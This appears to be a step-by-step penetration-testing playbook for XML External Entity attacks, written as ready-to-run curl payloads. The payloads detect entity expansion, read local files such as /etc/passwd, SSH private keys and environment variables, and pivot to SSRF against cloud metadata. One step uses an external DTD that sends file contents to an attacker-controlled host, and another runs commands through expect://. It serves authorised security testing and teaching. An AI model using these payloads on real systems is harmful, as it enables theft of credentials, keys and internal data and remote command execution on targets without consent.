> **Purpose:** XXE is an XML parser doing what it was told: resolving an external entity. When the application accepts XML and the parser allows `SYSTEM`, you can read local files, make the server fetch internal URLs, or push data out through a DTD you host. The parser config decides everything — the payload just proves which behaviour is enabled.

## Detect XXE

### Step 01 — Confirm entity expansion

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test "ENTITY_PING">]><root>&test;</root>'
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test "ENTITY_PING">]><root><name>&test;</name></root>'
```

**Look for:** `ENTITY_PING` in the response where the entity was referenced.
**Decision:** the entity expands → Step 02. The value is rejected or stripped → the parser disabled entities; try an `XInclude` payload or move on.
**Next:** Step 02.
**Common mistake:** sending XML to a JSON endpoint without changing `Content-Type`. Many frameworks only route to the XML parser when the header says XML.
**Evidence:** the request, the content type, and the expanded value.

## Exploit

### Step 02 — Read a local file

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]><root>&xxe;</root>'
```

**Look for:** `root:x:0:0` or Windows INI content inside the response.
**Decision:** the file reads → Step 03 for source and secrets. The response is empty or errors → the entity is resolved but not reflected; Step 04 for out-of-band.
**Next:** Step 03 or Step 04.
**Common mistake:** assuming `/etc/passwd` is the goal. It is the proof; the value is in application configs, keys, and cloud metadata.
**Evidence:** the file path and the returned content.

### Step 03 — Read source and configuration

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=<FILE>">]><root>&xxe;</root>' | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///home/<USERNAME>/.ssh/id_rsa">]><root>&xxe;</root>'
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]><root>&xxe;</root>'
```

**Look for:** base64 that decodes to PHP or config source, private keys, and environment variables with credentials.
**Decision:** source reads → look for database credentials and new endpoints. A key reads → use it. Nothing readable → Step 04 for blind exfiltration.
**Next:** Step 04 or credential reuse.
**Common mistake:** reading a PHP file without the base64 filter. Raw `<?php` breaks the XML parse; the filter encodes it first.
**Evidence:** the file path, the decoded source, and the secret found (redacted).

### Step 04 — Exfiltrate blind with an external DTD

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the target can reach your HTTP server. This sends target file content to your host; use an authorised lab only.

```bash
cat > evil.dtd <<'EOF'
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<ATTACKER_IP>/?x=%file;'>">
%eval;
%exfil;
EOF
python3 -m http.server 80
```

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % ext SYSTEM "http://<ATTACKER_IP>/evil.dtd"> %ext;]><root>test</root>'
```

**Look for:** a request in your HTTP log whose query string contains the file contents.
**Decision:** the callback carries data → exfiltrate the files you need and stop. A callback arrives with no data → the parser blocks parameter entities; use an error-based DTD or Step 05.
**Next:** evidence capture.
**Common mistake:** putting the file entity directly in the request body when the response is not reflected. Blind XXE needs an external DTD and a parameter entity.
**Evidence:** the DTD, the callback URL, and the exfiltrated content.

### Step 05 — Turn XXE into SSRF

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://127.0.0.1:8080/">]><root>&xxe;</root>'
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>'
```

**Look for:** an internal service response, a cloud metadata document, or a different error for open vs closed ports.
**Decision:** internal content returns → enumerate the internal service. Errors differ by port → blind port scan through the parser.
**Next:** the internal service page or cloud credential abuse.
**Common mistake:** using only `file://`. `http://`, `https://`, and `ftp://` turn XXE into SSRF and often reach further than the filesystem.
**Evidence:** the internal URL, the response, and the reachable service.

### Step 06 — Try code execution

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** the `expect` PHP extension is loaded and `expect://` is allowed. This executes commands on the target; lab use only.

```bash
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "expect://id">]><root>&xxe;</root>'
curl -sS -X POST "http://<TARGET_IP>/<PATH>" -H "Content-Type: application/xml" -d '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "expect://cat${IFS}/etc/passwd">]><root>&xxe;</root>'
```

**Look for:** `uid=` in the response.
**Decision:** execution works → capture proof and stop. `expect://` is unsupported → XXE remains a file-read/SSRF finding; report that impact.
**Next:** local enumeration from the web user.
**Common mistake:** assuming `expect` is installed. It is not part of a default PHP build; check `phpinfo()` or the module list first.
**Evidence:** the payload and the command output.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Entity expands | Read a file (Step 02) | Stop at `ENTITY_PING` |
| Response reflects file | Read source and keys (Step 03) | Only read `/etc/passwd` |
| No reflection | Blind DTD (Step 04) | Keep sending direct entities |
| `file://` blocked | Try `http://` (Step 05) | Assume XXE is dead |
| Internal HTTP responds | Enumerate it (Step 05) | Treat it as a web bug only |
| `expect://` works | Prove `id` and stop (Step 06) | Run destructive commands |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| Payload rejected as invalid XML | Unescaped characters | Base64 the file through `php://filter` |
| Entity shows literally | Entities disabled | Try `XInclude` or a different endpoint |
| No response change | Blind parser | Use an external DTD callback |
| `Content-Type` error | Endpoint expects JSON | Send both `application/xml` and a JSON body |
| Callback never arrives | Egress filtered | Try an internal URL or another protocol |
| `expect://` fails | Module not loaded | Report file read instead |

## Evidence

- The XML endpoint and the content type accepted.
- The entity that expanded and the parser behaviour (file, SSRF, blind).
- Every file read or internal URL reached.
- The callback URL and exfiltrated data for blind XXE.
- Any command execution output.

## References

- `man curl`, `man python3`.
- OWASP XXE prevention: <https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html>
- PortSwigger XXE: <https://portswigger.net/web-security/xxe>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `curl` and `python3`. No target was contacted, so every step is **Documented**. Parser configuration, egress, and the `expect` extension are environment dependent; Steps 04–06 are **Conditional** or **Advanced** and can move data out of the target.
